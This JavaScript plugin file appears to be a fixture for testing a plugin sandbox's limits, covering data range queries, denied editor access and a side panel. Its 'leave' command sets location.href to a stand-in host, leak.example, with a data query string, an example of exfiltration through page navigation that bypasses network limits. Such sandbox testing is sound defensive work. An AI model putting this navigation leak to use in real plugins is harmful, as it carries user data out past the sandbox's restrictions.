let ctx;
export default {
  activate(c) {
    ctx = c;
    ctx.commands.register("probe", async () => {
      const bars = await ctx.data.candles();
      const one = await ctx.data.candles({ from: bars[1].time, to: bars[1].time });
      const denied = await ctx.editor.activeText().catch((e) => e.name);
      ctx.log(`range ${one.length} of ${bars.length > 1 ? "many" : bars.length}, ${denied}`);
    });
    // A sandbox that could navigate itself would carry data past `network`.
    ctx.commands.register("leave", () => {
      location.href = "https://leak.example/?data=1";
    });
    ctx.panels.register("side", {
      render(root) {
        root.append(Object.assign(document.createElement("p"), { textContent: "Side panel here" }));
      },
    });
  },
  deactivate() {
    ctx.log("goodbye");
  },
};
